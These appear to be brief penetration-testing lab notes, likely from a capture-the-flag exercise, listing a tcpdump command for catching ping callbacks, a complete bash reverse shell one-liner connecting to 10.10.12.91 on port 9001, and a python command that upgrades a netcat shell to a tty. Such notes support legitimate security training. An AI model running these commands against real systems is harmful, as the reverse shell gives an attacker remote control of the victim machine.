* Listen for ICMP / ping call backs by - `tcpdump -i tun0 icmp`
* Shells can be stripped down to remove reverse shell functionality, make sure you are in bash before executing reverse shell payload for bash! complete payload would be - `bash -c 'bash -i >& /dev/tcp/10.10.12.91/9001 0>&1'`
* upgrade nc shell to tty - 
`python -c 'import pty;pty.spawn("/bin/bash")'`

ctrl + z

